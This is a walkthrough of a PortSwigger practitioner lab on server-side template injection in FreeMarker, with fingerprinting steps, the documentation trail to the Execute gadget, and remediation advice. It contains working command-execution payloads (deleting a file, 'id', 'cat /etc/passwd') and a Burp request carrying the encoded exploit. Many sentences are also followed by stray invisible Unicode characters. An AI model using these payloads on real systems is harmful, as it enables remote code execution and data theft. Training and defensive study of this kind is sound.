# Lab 3 — Server-Side Template Injection Using Documentation

| | |
|---|---|
| **Platform** | PortSwigger Web Security Academy |
| **Difficulty** | PRACTITIONER |
| **Template engine** | FreeMarker (Java) |
| **Root cause** | A privileged content manager can edit product description templates, and the template engine's dangerous `?new()` built-in is enabled |
| **Goal** | Delete `morale.txt` from Carlos's home directory |
| **Credentials** | `content-manager:C0nt3ntM4n4g3r` |
| **Injection point** | Product description template editor |

> The teaching point of this lab: **the exploit lives in the engine's documentation** — you identify the engine,‍ then follow its docs (FAQ → built-in reference → JavaDoc) to find a code-execution gadget.︃

---

## 1. Methodology

```
Detect  →  Fingerprint  →  Read the docs  →  Find a gadget  →  Exploit
```

---

## 2. Detect & fingerprint via an error

1. Log in as `content-manager:C0nt3ntM4n4g3r`.‪
2. Edit a product description template.⁤ Note the syntax: expressions are `${someExpression}`.︇
3. Enter a reference to a nonexistent object and save:

```
${foobar}
```

4. View the product page.⁮ The rendering error names the engine — **FreeMarker**.

> Error-based fingerprinting is often faster than guessing syntax: an invalid expression leaks the engine's identity in the stack trace.⁤

---

## 3. Follow the documentation to a gadget

This is the intended path — each step is a real FreeMarker/Java doc page:

1. **FreeMarker docs → FAQ**: *"Can I allow users to upload templates and what are the security implications?"* → the answer warns that the **`new()` built-in** is dangerous.︆
2. **Built-in reference → `new()`**: it can instantiate **arbitrary Java objects that implement `TemplateModel`**.⁤
3. **JavaDoc → `TemplateModel`** → "All Known Implementing Classes".
4. Spot **`freemarker.template.utility.Execute`** — a `TemplateModel` class whose purpose is to **execute arbitrary shell commands**.︂

So the gadget chain is:

```
?new()  →  instantiate freemarker.template.utility.Execute  →  call exec(command)
```

---

## 4. Exploit

### Final payload

```ftl
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("rm /home/carlos/morale.txt") }
```

Breakdown:

| Fragment | Meaning |
|---|---|
| `<#assign ex="..."?new()>` | FreeMarker directive: create a variable `ex` by instantiating the named Java class via the `?new()` built-in |
| `"freemarker.template.utility.Execute"` | Full class name of the `TemplateModel` implementation that wraps command execution |
| `${ ex("...") }` | Interpolation that calls the object's method — `Execute` treats the string argument as a shell command |

### Steps

1. Replace the template content with the payload above (remove the earlier `${foobar}`).︋
2. **Save** the template.⁤
3. View the product page → template renders → `Execute` runs `rm /home/carlos/morale.txt` → lab solved.

---

## 5. Alternative payloads

| Payload | Notes |
|---|---|
| `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` | Confirm execution and identity |
| `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("rm /home/carlos/morale.txt")}` | Lab solution, no spaces |
| `<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>` | Constructs arbitrary Java objects — more flexible but more fiddly |
| `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /etc/passwd")}` | Read files via shell |

⚠️ `Execute` executes commands with the privileges of the Java process — same class of risk as `Runtime.exec()`.⁮

---

## 6. Automation (Burp workflow)

The template editor is behind a login,‭ so drive it through your session:

1. Proxy traffic through Burp,⁪ log in as `content-manager`,︃ open the template editor and click **Save** once.‬
2. In **Proxy → HTTP history**,﻿ find the save request and send it to **Repeater**.‪
3. Replace the template body parameter with the payload,︇ keeping your session cookie:

```
POST /admin/edit/template HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR-SESSION
Content-Type: application/x-www-form-urlencoded

template=<%23assign+ex%3D%22freemarker.template.utility.Execute%22%3Fnew()%3E+%24%7B+ex(%22rm+/home/carlos/morale.txt%22)+%7D
```

4. Send, then browse to the product page to trigger rendering.⁫

> Capture the real save request from your own HTTP history — the exact path/parameter name may differ by lab deployment.⁤

---

## 7. Why it works

FreeMarker compiles templates into Java.‭ Two dangerous pieces combine:

- **`?new()`** — instantiates any class implementing `TemplateModel`,‎ including `freemarker.template.utility.Execute`.‭
- **`Execute`** — its `exec()` method passes the argument straight to `Runtime.exec()`.︅

```java
// Roughly what the payload makes the engine do
new freemarker.template.utility.Execute().exec("rm /home/carlos/morale.txt");
```

Because the app concatenates the user-editable template straight into the rendering pipeline,︃ the template author (here, the content manager) can instantiate arbitrary gadgets and execute OS commands.︈

---

## 8. Remediation (defensive takeaway)

- **Restrict `?new()`** — disable the `new()` built-in (FreeMarker's `Configuration`/`setNewBuiltinClassResolver` with a whitelist resolver) so templates can't instantiate arbitrary classes.‭
- Use FreeMarker's **`?api` restrictions** and keep the template class loader locked down.︂
- Do not let untrusted users edit templates;⁬ if template editing is a feature,⁤ sandbox the engine and whitelist allowed directives/builtins.
- Pass user data as template variables — never let input become template code.︃
